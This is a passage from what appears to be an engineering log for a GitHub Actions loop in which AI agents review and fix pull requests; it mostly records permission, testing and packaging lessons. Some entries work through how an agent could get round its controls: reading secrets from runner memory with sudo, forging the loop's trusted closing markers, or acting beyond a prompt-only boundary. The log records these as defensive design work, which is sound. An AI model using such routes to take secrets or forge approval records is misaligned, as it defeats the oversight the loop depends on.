So every verdict v0.3.0 tried to post was rejected, on every pull request.

Two things made it worse than a missing line in the checks box:

- **The round rule reads those statuses back.** With none ever posted, every review was a round 1,
  so the bound that stops a second fix round off one human label was silently off for the whole
  release. Nothing looped only because `agent:fix` is still a human's to add.
- **The warning blamed the grant.** It named `statuses: write` as the cause of any refusal, so the
  one signal the run did give pointed every adopter at their own caller.

Nothing that could have caught it ran: 987 tests held the descriptions to the table, to the
140-character limit and to each other, and none can see what GitHub accepts. The fix splits the
heading from a marker-free `label` that fronts the description, adds a test that no description
carries a character GitHub refuses there, and makes the warning print GitHub's reply and say that a
422 is ours. The general lesson is the one the 2026-09-19 entry drew from the other side: a
constraint that lives only in the remote API is untested until something real calls it, and the
first real call was the release.

## 2026-09-24 — v0.4.0 closed no thread it verified, and said on each one that it had

Round 2 on #128 verified round 1's only finding fixed. The resolve step replied into the thread and
then logged `gh: Resource not accessible by integration` for the resolve. The thread stayed open
under a reply reading *"Resolved by the review that checked it"*. The step was `continue-on-error`
and its failure arm was an `echo`, so the run was green and nothing on the pull request said the
close had not happened.

It then piled up. An open thread is carried into the next review, which verified it again and posted
another `**Verified fixed.**`. The fix agent was shown every open thread, and it replied "already
settled" on those as well. On #130's ten rounds the oldest thread had thirteen replies, nine of them
the same verification.

The step's own comment claimed that resolving a thread is not a `contents:` write. That was the
assumption, and no test could check it. A scratch pull request settled it
([run 36057777753](https://github.com/jeffwlawson/agent-workflows/actions/runs/36057777753)): same
token, same kind of thread, `pull-requests: write` in both jobs. The reply succeeded under either
grant. `resolveReviewThread` came back `FORBIDDEN` under `contents: read` and resolved under
`contents: write`. The first attempt at the probe failed on a malformed mutation of its own, which
is the other reason to run one rather than reason about it.

The fix (#133) moves the resolve into a job with the write and nothing to write with, and makes both
halves idempotent: a thread whose latest word is already the workflow's closing reply gets the
resolve retried and no second reply, and is not shown to the fix agent at all. The lesson is the
2026-09-23 entry's again, one API over: a permission the remote grants per mutation is untested
until a real token asks, and a failure arm that only `echo`s turns that first real ask into a
release of silence.

## 2026-09-25 — the fix for the silent resolve asserted a second unprobed behaviour

The commit above was written around a probe and then made a claim it had not probed: that a caller
still granting `contents: read` would keep working, post its replies and leave its threads open. The
review round on it said that has never been observed, and it is wrong. A called job cannot hold more
than its caller granted, and GitHub refuses the elevation rather than trimming it — the run fails
before any job starts, with `The workflow is requesting 'contents: write', but is only allowed
'contents: read'` and, nothing having run, no job log to read it in. An adopter who moves the pin
without moving the grant loses reviews outright.

No probe this time either: the run doing the fixing holds no token, and the correction rests on
GitHub's documented rule plus the same failure reported against other repositories that added a
required caller permission to a reusable workflow. Said that way in the text rather than asserted,
because that is the whole of the 2026-09-23 and 2026-09-24 lesson and the entry above is what
happens when it is not.

It generalises past this release. Every job in this loop declares the scopes it spends, so an
under-granting caller has always failed this way — which makes most of `docs/ADOPTING.md` §4's
"without it, the step 403s and the run stays green" prose a description of a state that stopped
occurring when the loop split into caller and called workflow. One row is corrected here; the rest
is named at the head of that table and is somebody's next ticket.

The other half of the round was smaller and the same shape. A thread carrying its own closing reply
was being dropped from the rendered feedback to stop the fix agent answering "already settled" on
it every round. Dropping it took the evidence with the noise: the finding's quote and its failure
scenario live in that thread's first comment, and the review is handed the finding regardless and
rules `open` on anything it cannot settle. An `open` ruling on a thread nobody rendered is a finding
counting toward the verdict that `agent:fix` is never shown and cannot reply to. It is marked now
instead of dropped, with one line saying the close is what is outstanding.

## 2026-09-26 — the reply cap read one comment, and the loop's other half wrote the next one

Round 3 on #133. The marker that stops a second `**Verified fixed.**` was "is the thread's *latest*
trusted comment one of our closing replies?", and the same round put such a thread back in front of
`agent:fix` so a reply could still land on it. Those two decisions are incompatible: a fix run owes
an outcome on every thread it was shown, posts it as `github-actions`, and that outcome is then the
latest comment — so the next review saw no record, replied again, and the pile-up returned one round
later than before. A fix round for some unrelated finding was enough to trigger it.

The marker now walks back from the end, over our own later comments, and stops at the first comment
that is not ours. A *human* answering is what reopens a thread; the workflow answering itself is
routine. The lesson is about the shape rather than the field: "the last thing said" is not a durable
record in a place the loop itself keeps talking, and the only reason this one looked durable is that
the round that introduced it changed who talks there in the same commit.

The round also found the paste-able review caller in `docs/ADOPTING.md` §4 still granting
`contents: read`, in the commit that moved every other copy in that same file. `PIN` reads the two
caller *sets*, and nothing read a fenced block in a document — so that snippet is now held equal to
`examples/callers/review.yml` by value. Two copies of a grant, one of them under test, is the same
arrangement `init`'s label table and §3 have been in since #61.

## 2026-09-26 — the record of a close was prose, in the one place the loop's own fixer types

Round 4 on #133, and the same shape as round 3 one layer down. The reply cap now walks back over the
workflow's own comments correctly, but what it *recognised* on each of them was the reply's opening
words — `**Verified fixed.**` and `**Closed as won't fix.**`. Those words are rendered verbatim into
the `inline` surface, the fix agent is shown that surface, it owes an outcome on every thread in it,
and its outcomes are posted **by the same bot the reader trusts**. So a fix reply opening with them
said "this thread already carries its closing reply", the next review skipped its own reply, and the
thread closed with the fixer's claim as the only record of why — which is exactly what the
reply-first, resolve-second ordering exists to prevent. Round 3 fixed *which* comment was read and
left *what* was read in it alone.

The mechanism was already in the file next door and had been since #110: a hidden marker the
workflow writes and `withoutFindingMarkers` takes out of every string a model wrote, at each schema
boundary. A closing reply now ends with `<!-- agent-resolution ADDRESSED -->`, and the reader takes
that and nothing else. The strip matches the family by **name** with whatever payload follows, so it
is wider than the reader on purpose: a strip narrower than some reader of the same family is a marker
a model can write.

The lesson is CONTEXT.md's own sentence, which this commit had to be told twice: *text is never
matched across rounds* (#109, decision 2). It was written about a finding's identity surviving a
rewording, and it holds for the same reason in the other direction — a string the loop shows a model
is a string that model can write back, and prose is the one format both halves of this loop speak.

The round's other finding was the upgrade path. §0 says `init` does not carry across a change a later
release made to a caller body, and *Keeping the pins fresh* recommends Dependabot without saying the
same thing — it moves the `@ref` and nothing else, which for this release means a caller pinned to a
version whose `resolve` job declares `contents: write` while the caller still grants `read`: no
review at all, and no job log. Said there now, with `doctor` after a pin bump as the rule.

## 2026-09-26 — the reply cap held one half of a loop that has two halves

Round 5 on #133. Three rounds in a row now on the same thread-closing machinery, each finding the
previous round's fix true of the half it was written for and silent about the other one.

A thread whose resolve failed carries its closing reply and stays open. The review half stopped
replying twice to it in round 1 (`alreadyReplied`), round 3 made that record survive the loop's own
next comment, and round 4 made the record a marker rather than prose. What none of them touched is
that `agent:fix` is *also* handed that thread, owes an outcome on every thread it is handed, and has
its outcomes posted by the same bot — so the pile-up the issue asked to cap carried on arriving, one
comment per fix round, on exactly the threads the cap was about. Round 2 had made this reachable by
putting the thread back into `threadIds` to keep its evidence in front of both agents, which was the
right call for the evidence and the wrong one for the reply.

The fix is that *rendered* and *answerable* stop being the same list: such a thread stays in
`inline`, and its id leaves `threadIds`, which is the whole of what `filterOutcomes` keeps an
outcome for. The line already under the thread says so as well, because an agent told why it is
being shown something writes a better commit than one whose answer is silently dropped.

The lesson is about where a cap goes. A rule enforced on the writer is a rule per writer, and this
loop has two of them writing into the same thread under the same identity. The durable version is
the one the *channel* enforces — the list of ids a reply can be posted to — and it took three
rounds to move down to it because each round's symptom appeared in the half that had just been
fixed.

The round's other finding was `doctor`'s, and the same class one layer out: `contents: write` on a
review caller is the first required grant whose failure is a wrong **value** rather than an absent
line, and the fix string was written for absence. "Add `contents: write` to that job's
`permissions:` block", followed literally on a block that reads `contents: read`, produces two
`contents:` keys and a workflow GitHub refuses to parse — the `startup_failure` with no job log the
row exists to prevent. It now says *change* where the line is present, and a case derived from the
grant cells holds every row to that.

## 2026-09-27 — five rounds on one class of bug, and every member was reachable in round 1

#130 took five review rounds and four fix rounds, and every finding in them was the same defect: the
list of changed files, parsed out of the patch text, missed a kind of path. Round 1 found a path
spelled differently. Round 3 found deletions and renames, labelled *previously missed*. Round 4 found
quoted names. A human then found spaced ones. Round 5 found quoted-and-spaced. Each fix round
repaired exactly the members it had been shown, added a test for each, and left the others — and each
review round then found the next one, so the cost was two rounds per member of a class that could
have been enumerated in one sitting. `git diff` on a scratch repository full of unusual file names
produces all of them in a second, and nobody ran it: the fixtures were written from the parser, so
they agreed with it.

The class was removed by hand at the end (`1bd463e`, merged as `f5fa2f6`) by reading the file list
from `git diff --name-status -z` — a NUL-separated format with no decorations to undo — instead of
from the patch. No round of review or fix proposed that. Each one had a working special case in front
of it, and a special case that works is the strongest argument against the redesign that would make
it unnecessary.

What made a wrong file list dangerous rather than untidy was #130 itself, which is the part worth
keeping. Before it, a finding in a file the parser could not name was a body entry; after it, such a
finding is **demoted to a follow-up** — filed after the merge, counting nothing toward the verdict.
So the change that turned a loud failure into a quiet one is the same change that introduced the
class, and reviewing it as *does the new demotion work* rather than *what can reach the new
demotion* is what let round 1 pass a list with four holes in it.

Three instructions, in `review/prompt.md` and `fix/prompt.md` (#137). The review now has, in *What to
check*, a named item for a change that makes something which used to block, fail or be loud pass
quietly: list every input that can reach the quiet path, check each against the code, report the gaps
**in one round as one class**, and say whether it could fail closed instead. The fix now treats a
finding as one member of a class — name the class, cover its members in the same commit, read the
earlier rounds for a cause that repeats, and propose a different design in a top-level comment rather
than adding another special case. And both halves say that code reading another program's output is
tested against output that program produced, never against a hand-written sample or one worked out
from the parser.

The lesson is about where a loop converges rather than about paths. A reviewer that reports the member
it found and a fixer that repairs the member it was shown are each behaving correctly, and together
they are an algorithm that finds one member per round with no bound on the rounds — the *previously
missed* label is what that looks like from inside, and it reads as diligence. Neither half can be
fixed alone: a review that enumerates the class hands a fixer that fixes instances a longer list, and
a fixer told to generalise from one instance is guessing at what the review already knew.

Review of that change found the third instruction unreachable as first written. *What to check* item
4 asked for a fixture the program produced — run it on the cases that matter — and the cases that
matter are inputs no checkout contains, while `BOUNDARIES` said *Do not modify files* and the prompt
calls that section the full list of what a reviewer must not do. So the instruction asked for a run
whose input could not exist: a reviewer keeping the boundary falls back to reading the parser, which
is the #130 failure the item exists to remove, and one ignoring it crosses the only control there is,
since nothing restricts the tools. The boundary is now scoped to the **checkout** — nothing in it
edited, added or removed — with the exception stated where the boundary is, a scratch directory
outside it to build an input in. The general shape is worth watching for: an instruction that asks
for work a boundary elsewhere in the same prompt forbids is not a weaker instruction, it is one that
silently selects whichever half the reader weighs more.

## 2026-09-27 — two branches bounded their spawns at the same figure and neither could see the other

#139 bounded the real-`gh` spawns at 60 seconds. #144 then made that figure the suite's `testTimeout`
and exported it, and wrote the convention down: a synchronous spawn is bounded at
`SUBPROCESS_TIMEOUT`, "imported rather than repeated". #145 was open at the same time, bounding the
release-hook spawns in `tests/sync-version.test.ts`, and wrote its own `const SPAWN_TIMEOUT =
60_000` — the same number, arrived at from the same measurement, and equal by coincidence rather
than by construction. Neither branch's tests could see the other's literal, and neither review
round could either until #145 merged first and made the reconciliation the second one's problem.

What the second branch inherited was not just the duplicate. #145 also gives a multi-spawn test a
ceiling of `spawns * SPAWN_TIMEOUT` — up to 540 seconds — while #144's comment beside the constant
said a ceiling "must not sit *above*" a spawn bound. Both rules are right about the case their
author had in front of them: a ceiling under the sum of a test's children's bounds fails while every
child is still inside its own, and a ceiling over one spawn's bound makes a report of the ceiling
ambiguous. They only look contradictory because one was written from a file with one spawn per test
and the other from a file with seven.

The settled form is that the suite-wide ceiling is **one spawn's worth**, a test making one needs no
`it()` timeout at all, and a test making several raises its ceiling to a *multiple of the same
figure* — which hides no hang, because the spawn's own bound still fires first and the spawn is what
reports it.

The lesson is about what a convention in prose can hold. "Imported rather than repeated" was true of
every file the sentence's author had read, and a branch written in parallel violated it without ever
disagreeing with it. `tests/vitest-config.test.ts` now fails if any file under `tests/` writes the
number out, with the spellings derived from the constant rather than pinned — so the next parallel
branch is stopped by the gate instead of by a reviewer noticing two literals a week apart. A rule
that only a reader can apply is a rule that holds for as long as one reader sees both copies.

Review then found the same shape twice more inside the fix itself. The convention went in absolute —
"a test that spawns synchronously bounds the spawn" — from an enumeration of the one file the author
was editing, and `tests/common.test.ts` reaches the real `execFileSync` past its own module mock to
run `jq`, twice, unbounded; one of those is in a `describe` body at collection, the exact
out-of-reach case the bullet was written for. And the check meant to make the *other* half enforced
read `tests/` with a non-recursive `readdirSync`, so a test in a subdirectory could write the
literal with nothing red. Two rules stated repo-wide, each verified against the part of the repo
that happened to be open.

So the correction to "a rule only a reader can apply holds while one reader sees both copies" is
that a rule a *check* applies holds only as wide as the check looks. The scan is recursive now, and
a planted `tests/<dir>/x.test.ts` fails it by name.

## 2026-09-27 — the correction that was reasoned about got probed, and it was wider than the row it fixed

The 2026-09-25 entry above corrected one claim from GitHub's documented rule and no run: that a
caller still granting `contents: read` would review and leave its threads open, when in fact the
elevation is refused and the run never starts. It then named the generalisation and left it — "most
of `docs/ADOPTING.md` §4's 'without it, the step 403s and the run stays green' prose a description of
a state that stopped occurring", one row corrected, "the rest is named at the head of that table and
is somebody's next ticket". #146 is that ticket, and the first thing it did was the probe the
previous two corrections each declined for want of a token.

Four cases in a throwaway public repository, each caller granting one scope less than the job it
called declared, each with a fully granted control: `checks: read` omitted on a **public**
repository, `contents: read` omitted so the level became `none`, a caller with **no**
`permissions:` block against a *restricted* default token, and `statuses: write` omitted. All four
were refused at startup. Every control succeeded. **No case reached a step**, which is the one
sentence the whole ticket turns on: a job that does not start cannot 403, so every "the step warns",
"the poll spends its budget", "the push 403s with the agent pass already spent" account was
describing a run nobody can have.

Two of the four mattered more than the correction they were run to confirm.

The **no-`permissions:`-block** case was the escape hatch the 2026-09-25 correction invented to keep
the old prose true of something: a caller with no block runs with the default token, and the 403
narratives were moved there rather than deleted. The default token is a ceiling like any other, so
that caller is refused too. Nothing left in the loop produces the run-time 403 the notes described —
the only configuration that under-grants nothing is the *permissive* default, which grants every
scope write and so is never short.

And `doctor` had built two severity classes on the same model. `checks: read` was a warning on a
public repository "where the same call is served without it", and `follow-ups`' `contents: read` a
warning everywhere because "nothing is known to fail without it". Both are arguments about which
call a token is refused, and both were retired: the severity is not a property of the scope at all,
it is a property of the call chain, so the per-row `absence` column is gone and the reason is written
once in `diagnose`. That is the shape worth remembering — an axis in a table that turned out to be
the same answer in every row, because every row's reasoning was about a layer the code had moved on
from.

The quoted message was wrong too, in three files, in a way only a run could show: not `The workflow
is requesting 'contents: write', but is only allowed 'contents: read'` but `Error calling workflow
'…'. The nested job 'resolve' is requesting 'contents: write', but is only allowed 'contents: read'`
— and GitHub files it as an **Invalid workflow file** annotation on the run page, which `gh run view`
reports only as "a workflow file issue". "No job log to read it in" was true and incomplete: the
refusal names both the scope and the file, in the one place nobody looks until they wonder why a
label did nothing. `doctor` paraphrases rather than quotes it, because the job the annotation names
is the *called* one and the table has never known those job ids.

The lesson is the 2026-09-23 and 2026-09-24 entries' for the third time, with the sharpening those
two do not carry: a correction made from documentation is still an unprobed claim, and it will be
narrower than the truth in whichever direction the author was not looking. Both earlier entries drew
"probe the remote API". This one adds that a probe answers the question you ask *and* the ones next
to it — three of the four cases here were run to confirm a correction already believed, and two of
them removed a documented escape hatch and two severity classes nobody had put on the ticket.

And the sweep that carried the correction was itself narrower than the truth, in the direction its
author was not looking. It moved the docs, the table and every comment describing a *grant*, and
left four live strings a run prints — `update-branch`'s two verdict warnings, `review`'s twin, and
the CI wait's blind-review `::error::` — each still naming a missing caller grant as the cause of
the 403 it hedges about. They read as run-time diagnostics rather than as prose about permissions,
so a grep for the claim found them and a reading of the diff did not. Every one of them is a
sentence sending an adopter whose caller is already correct off to fix it, which is the failure
`review.yml`'s resolve warning had already been rewritten to avoid — one copy corrected, the
pattern left. The rule that would have caught it: a correction to *what a failure is* is a change
to every message that names that failure, and the messages live where the failure happens rather
than where it is described.

## 2026-09-27 — the test that pinned the paragraph stopped one line above the claim

The entry above closed on "a correction to *what a failure is* is a change to every message that
names that failure", and the round that applied it still left one. `review.yml`'s `permissions:`
block carries a docblock spelling the grant/bound split out at length and a comment per scope
underneath; the sweep rewrote the docblock and `statuses: write`'s two lines below it kept the old
model — "the caller has to grant it too. Without it the review posts and no verdict appears" —
while that scope's comment in **both** caller sets was corrected. A reusable contradicting its own
caller on one scope, which is what a file-at-a-time sweep leaves behind.

Two things hid it, and neither is the author's attention. The greps were for `403` and "a caller
missing"; the surviving sentence names no status code, so it is invisible to a search for the claim
and legible only to a reading. And `tests/workflows.test.ts` *did* pin that block — it was written
for the 2026-09-21 correction to the same paragraph — but it read from the first comment line above
`permissions:` down to the key and stopped there. The scopes are below the key. A guard whose
surface is one paragraph of a comment passes on that paragraph being right, however many copies of
the retired claim sit three lines under it.

So the guard is per scope now, over both halves, and it fails by name on the file that disagrees.
The general form is worth more than the fix: **a prose guard is only as wide as the text it
reads**, and a surface chosen to cover the sentence that was wrong last time covers exactly that
sentence. The block was the unit a reader would have said it guarded; the paragraph was the unit it
guarded.

A blunter rule was tried first and rejected, which is the other half of this. Banning the retired
construction outright — no `permissions:` comment may say "without it" — failed on four comments
that are correct: `resolveReviewThread` is refused "to a token without it", agent-fix labels
"unguarded without it", a public repo's check runs read "without this scope". The claim is wrong
only where it is about a *caller's* grant, and no phrase in it says which. A guard that cannot tell
the two apart is one the next author deletes.

## 2026-09-27 — the guard written to be wider than a paragraph could still have read nothing

The entry above widened a prose guard from one paragraph to every scope comment in both halves, and
the widening was a `permissionComments(file, "statuses: write")` fed straight into `it.each`. The
match is exact — `l.trim() === scope` — so a quoted `statuses: 'write'`, a trailing inline comment or
a reindented block drops that file from the list. `it.each` over an **empty** array registers *zero*
tests and passes the file. So the guard whose whole point was that it fails by name had a state in
which it asserts nothing at all and `verify` stays green, and the mutation confirming it took one
character.

A derived case list is two claims and only one of them was being made: *these comments say the right
thing*, and *these are the comments there are*. The second is the one that decays, because it depends
on a matcher rather than on the text, and nothing about a green run distinguishes "every case passed"
from "there were no cases". So the coverage claim is its own test now, and it is an equality against
the parsed YAML — one entry per `permissions:` block that grants the scope — rather than a
non-emptiness check, which would have passed on five of six.

The rule is narrower than "assert your fixtures exist" and worth keeping in that form: **a
parameterised test carries no evidence that it was parameterised.** Where the parameters are derived,
the derivation needs an assertion of its own, beside the one it feeds.

Both guards are over a declared pair of scopes now — `statuses: write` and `checks: read`, the two
whose comment makes a claim about what a short caller pays — rather than over the one scope that was
wrong. Not over all six, for the reason the entry above records: the property is "says the right
thing", and a blanket ban on the retired construction fails on the comments where it is true.

And the sweep needed a third round for a reason the greps record. Round one looked for `403` and
`401`; round two for "without it"; this one turned up `statuses: write` described as "the likeliest
cause" in `docs/ADOPTING.md` §3b, in `review.yml`'s verdict step and in the test that pins it, and
`checks: read` named as "overwhelmingly the likelier cause" two paragraphs under a note that had
already been corrected. Each round's grep was for the phrasing the *previous* round had found. A
retired claim has as many spellings as it has authors, and the way to enumerate them is the surface
it is allowed to appear on — which is the guard above — not the words it used last time.

## 2026-09-30 — auto-fix never ran here, and the review said it had, seven times

Between 2026-09-22 and 09-30 this repository's auto-fix job ran seven times and failed seven times,
on `'agent:auto-fixed' not found`. The label had never been created here. Each failure came after the
review had already posted its verdict, and the verdict's round-1 wording is *a fix round has
started* — so seven pull requests carried a sentence that was false the moment the job behind it
went red, and a human added `agent:fix` by hand on every one of them. Across 40 regular PRs in the
same window, 17 needed that hand label; in the adopter, auto-fix was simply off.

`doctor` has an error-level check for exactly this — "auto-fix without its marker label" — and it
would have named the missing label and printed the command. Nothing ran it. A check that exists only
when someone thinks to run it is a check on the day of install, and configuration drifts after that
(#223).

The same sample showed the round-2 stop earning nothing: the loop deliberately halts after a fix
round and asks for "guidance, then `agent:fix`", and in nine such stops the guidance was given zero
times — the label was re-added bare. Both findings went into #200: a fix-round budget counted from
the PR rather than recorded by a label, and the round rule retired. The label was created by hand the
same day as a stopgap, to be deleted once #201 ships.

## 2026-09-30 — the first real PRD chain on slice PRs, and what one structural choice cost

jeffwlawson/mealie-mcp-server#14 was the first chain run on slice PRs (#171). It took 14h11m from
label to a ready PRD PR. 11h40m of that was one `agent:blocked` window (#199); of the 2h22m of active
time, about 100 minutes were slices parked on 🔵 because slice PRs got no CI, and the finishing pass
was 38 minutes of a human rebuilding evidence by hand. 115 workflow runs started; about 70% did
nothing.

The run filed ten issues against this repository (#199, #207, #209, #211, #212–#217). Read one at a
time, each is a bug with a fix. Read together, most trace to one decision: a slice PR's base is the
PRD branch, not the default branch. CI filters written for the default branch miss it; the branch it
targets drifts; `Closes #N` does nothing on a non-default base, so the chain closes sub-issues itself
— when the slice PR *opens*; the cursor sits on the parent while the verdict sits on the slice PR, so
every way a round can end needs a translator job; and every piece of evidence stays on the PR it was
found on. Neither design map (#115, #162) weighed the shape that avoids all of it — each slice a
review round on the one PRD PR — because each moved from the previous design to its nearest
neighbour: one PR reviewed once, then stacks, then slice PRs.

The lesson for the next map is about the option space rather than the options: when a design is
chosen by amending the last one, write down the alternatives that were *not* adjacent before choosing
between the adjacent ones. #222 carries the redesign; #227 tracks the whole change in order.

## 2026-10-01: a writer that outlived its reader by three slices

#249 removed the last of slice PRs from the install path and the docs, and the sweep for the retired
terms turned up one that was not vocabulary. `update-branch` still had a step that, on a draft PRD
PR, held back the review a conflict resolution asks for and left a `<!-- agent-resolved-merge -->`
marker instead, for the integration review to find. #244 had deleted that review's reader of the
marker along with the review itself; the writer stayed, with its test, which asserted the step
existed and was still green. Under the new chain every slice round is on that draft PRD PR, so the
first conflict resolution would have left the head with no verdict, and the approval gate would
have refused to move on, naming the ways on as though the round had ended.

Nothing failed, because a test that holds a writer in place says nothing about whether anything
still reads what it writes. The reader's test went with the reader, and the pair had no assertion
in common. The fix here deleted the step and asserted the marker is gone; the habit worth keeping
is the other half, when a reader is retired, grep for what it read, not only for what it was
called.

`docs/parity.md` §2a and §10 still describe the chain on slice PRs, and their tests pin that text. #249
named `CONTEXT.md` and `docs/ADOPTING.md` as the documents that must describe the chain as it now
is, and stopped there; the parity rewrite is a follow-up rather than something to fold in here.

## 2026-10-02: the token the agent could read was never the one being passed around

#306 stopped persisting the checkout credential and handed the PAT to the push alone, and its own
comment said what it did not cover: the push ran on the runner the agent had just left, with `sudo`.
Designing the fix for that turned up a shorter path than the one it was written about. The runner
process holds every secret its job names, from the job's first step, and an agent with `sudo` can
read its memory while it is still running — the route the tj-actions/changed-files compromise took
in March 2025. So the question was never only what a later step would hand over; it was which
secrets the agent's *job* names at all.

That had to be measured rather than assumed, and a throwaway probe on a `probe/*` branch did it: a
secret named only in a step that never ran was in the runner's memory before any step used it, and
one the job did not name was not, though the called workflow had been handed it. The same probe
answered the question the split depended on next — whether a `concurrency:` group declared on a
called workflow holds all its jobs, which it does.

It also found a reference nobody had counted. #304's transcript redaction named `secrets.AGENT_PAT`
in the agent's job to take the PAT out of the transcript, which put it on the agent's runner to do
so. Under the split the agent's job holds no PAT to redact. The habit: when a secret is kept out of
a job, grep the job for the name, not for the steps meant to use it.

## 2026-10-02: the three splits #307 promised, and the write one of them could not keep

#308 split `fix`, `update-branch` and `implement-prd` the way #307 split `implement`, and each
workflow's own shape asked something the first split did not. `update-branch` runs no agent on a
clean merge, so its agent's job became conditional and its publish job had to push a merge no agent
made; making that merge again on the publish runner, of the commit the gate merged, kept the push
off every runner but the fresh one. `implement-prd` pushes before its agent runs, and the gate names
no PAT, so the catch-up became a job of its own.

The one write that did not survive is the runner's own: `implement-prd`'s runner PATCHed the PRD
PR's progress list to show the slice *building* before the agent started, with the job token. That
token is read-only now, and the write is refused and logged as a warning the runner already had.
Keeping it would mean installing the runner in a second job just to render one table, and every
pin-count check in the release counts one `npm exec` per reusable. Recorded in CONTEXT.md rather
than worked around.

The suite caught nearly everything by itself, and the shape of what it caught is worth noting:
most failures were tests that looked a step up in "the" job by its id. A split run's steps are
spread across jobs, so a lookup by job id fails loudly, which is the good outcome; the quiet one
was `conditionOf`, which matched a step to its job by name and found the gate's `Checkout PR head`
for the agent's, until it compared whole steps.

## 2026-10-09: the shrinkwrap that shipped and was never read

#414 shipped an `npm-shrinkwrap.json` so that every `npm exec` of a release installed the tree the
suite ran, and added a publish step to check the registry marked the version as carrying it. v0.7.12
was the first release with the file, and that step went red on it: npm reads a dependency's
shrinkwrap only when the registry's metadata sets `_hasShrinkwrap`, and GitHub Packages never sets
it. The tarball carried the file, the file was right, and nothing would ever read it. The drift it
was meant to stop was already live: the lockfile held `yaml` at 2.8.1, and the registry had 2.9.1
inside `^2.8.1`.

#430 bundles the runtime dependencies instead, which npm installs from the tarball whatever the
registry says, and the shrinkwrap went rather than staying beside it: a file npm ignores is not
protection. The release grew from about 0.3 MB to 3.1 MB, nearly all of it `sandcastle`.

The cost a run pays is the first `npm exec` in each command step, which installs the package into
an empty cache. Measured before the release, from local packs only, since nothing can be on the
registry first: a pack of v0.7.12 and a pack of this change, built, each run five times as
`npm exec --yes --cache <empty> --package=<tarball> -- node -e 0` on a Linux runner (Node 24, npm
11). v0.7.12 took 1.18 to 1.35 s, resolving its two dependency ranges against npmjs.org; this took
2.01 to 2.11 s, about 0.8 s more per step, unpacking the bundled tree instead. #408 measured the
registry-backed install at about 1.5 to 2.2 s. The same timing against GitHub Packages waits for
the release that ships this, and is worth taking on its first run. The habit:
the check that read the registry, not the tarball, is the one that found it. A guard that relies on
another system's behaviour wants a check of that system, run on the first release.

## 2026-10-18: the runner npm could not find from the checkout

#473 installed the package early in fix's agent job, into `RUNNER_TEMP`, so `fix:prepare` and
`fix:bundle` could run it without the registry. Both run from `RUNNER_TEMP` and worked. The runner
step beside them was left as it was, `npm exec --prefix "$RUNNER_TEMP"`, run from the checkout,
where it does its git work. Before #473 that prefix was empty, so npm installed into its own cache
and put that on `PATH`. Now the package was already under the prefix, so npm installed nothing and
added no install directory to `PATH`: only `node_modules/.bin` of the directory it runs in and each
one above it (`libnpmexec` and `@npmcli/run-script`, npm 11.19). The first fix round on v0.8.6,
on #486, died `agent-workflows: not found` with exit 127, before anything could write a reason, in
every repository on that release.

The first fix proposed put `$RUNNER_TEMP/node_modules/.bin` on `PATH`. That `PATH` comes after the
checkout's own `node_modules/.bin`, which the PR's code had just had the chance to write, in a step
holding the agent's token. The runner now runs the install's binary by its path instead, and holds
no registry token. Nothing caught it because no test reads what `npm exec` does with the directory
it runs in, and the tests that held each step's shape held each step alone. The new check in
`tests/workflows.test.ts` holds the job: the package runs in one of three forms and no other, and
in a job that installs it early, every step runs from that install. The habit: a step moved into a
job changes what the steps beside it can find, and the job is what the test has to read.

## 2026-12-10: three prompt-touching PRs under #979, and the three seams that slipped

Conducting #979 (#960/#994, #932/#995, #341/#996) landed three prompt-touching changes in a row,
and every friction point sat in a seam around the loop rather than in the agents' code.

First, `skills/conduct/scripts/snapshot` died on #995 with `/usr/bin/jq: Argument list too long`.
`get()` already caches every REST body under `$cache/$key.json`, then reads it back into a shell
variable and hands `$pull`, `$status` and `$runs` to `jq` as `--argjson` argv arguments. After
several rounds and edits, `check-runs?per_page=100` crossed Linux's 128 KB `MAX_ARG_STRLEN`, which
broke both `snapshot` and `wait-until`. The fix is `--slurpfile` against the cache files already on
disk, for all three payloads, with a >128 KB payload in `tests/conduct-scripts.test.ts`.

Second, `#995` passed three loop reviews and still reached pre-merge check with three escapes: two
stale lines in `docs/platform-spec.md`'s own `fix` section (`AGENT_LOOP_LOGINS` still saying it
was read only for the staged-change marker, and a `Service orchestrator:` bullet saying "No run
link" 46 lines under the sentence that wired `RUN_URL`), plus two missing tests (`fix.yml`'s
optional `RUN_URL` wiring and a direct unit test for `githubReader.pullRequestFeedback`). The doc
misses repeat the 2026-09-27 lesson: the reviewer grepped for phrases it expected ("posts its
refusal", "open or resolved") and missed sibling claims in the section it was already editing. The
missing tests were mechanical gaps in the guards: `tests/platform-spec.test.ts` checks only required
inputs, skipping optional `RUN_URL`, and `tests/engine/writes.test.ts` has no exhaustiveness check
over `GitHubReader` (an audit turned up `labellers` still untested beside it).

Third, every PR in the batch hit the `Eval-Waiver:` hand-off, because each changed a prompt no
existing eval case measured, and `#932`'s new rule in `fix/prompt.md` (a scope-limiting maintainer
comment overrides minor findings) turned out to collide with an existing golden case:
`evals/fix/minor-finding-and-direction` (PR #732) ends its maintainer comment with "Keep everything
else. The loop's review is clean; this is only about making the controls trustworthy" while grader
01 requires fixing `fu-0b4e2f81` outside them. Finally, on `#995`'s re-review (`ba9ed1ec`), GitHub
refused `review:publish` and `review/publish.ts` threw `NOT_POSTED` without `error.cause`'s
message, while service `review:conclude` carries no run link, leaving `agent:blocked` with nothing
actionable on the PR.

The habits: never put API payloads on `argv` when they are already on disk; check mechanical
exhaustiveness (`GitHubReader` methods, reusable `RUN_URL` wiring) in tests rather than review
prose; read a modified `docs/platform-spec.md` command section end to end rather than grepping for
yesterday's wording; and when a prompt rule changes, check existing golden cases for instructions
that now contradict it.

## 2026-12-15: the table was copied row by row, and the label lists were searched by one name

The batch that replaced `issues-to-prd` with `to-queue` (#1032, #1035, #1038, #1040) left three
escapes the loop's review passed, all in prose that decides or lists something.

#1035 moved the readiness check out of a skill into `docs/agents/readiness-check.md`. The old table
had a row for "Still `needs-triage`, or not briefed"; the brief's new table kept the second half and
lost the first, so a briefed issue sent back to triage came out Ready. The PRD parent row also
matched before the open-blocker row, as it had in the skill, so a blocked PRD came out Ready though
`implement-prd:gate` refuses it. The review compared the table row by row with the old one and with
the brief, and passed it. Each row was right read alone. What was wrong was which row an issue
reached first, and a comparison of rows does not ask that.

#1032 added `agent:tracking` to the labels the dispatcher converges. Three passages list those
labels. The review searched for `agent:allow-protected`, the last one added, and found the one list
that names it. The lists in `docs/ADOPTING.md` and `docs/deploying-the-service.md` had missed that
label too, so the search could not reach them: a list that missed the last addition is found only by
its older members. #1035 repeated it on a smaller scale, where `docs/agents/domain.md` still called
`ticket-shape.md` the one doctrine file and only the second review saw it (#1036).

Two smaller ones sat outside the review. A `conduct` session read the callers' pin from a worktree
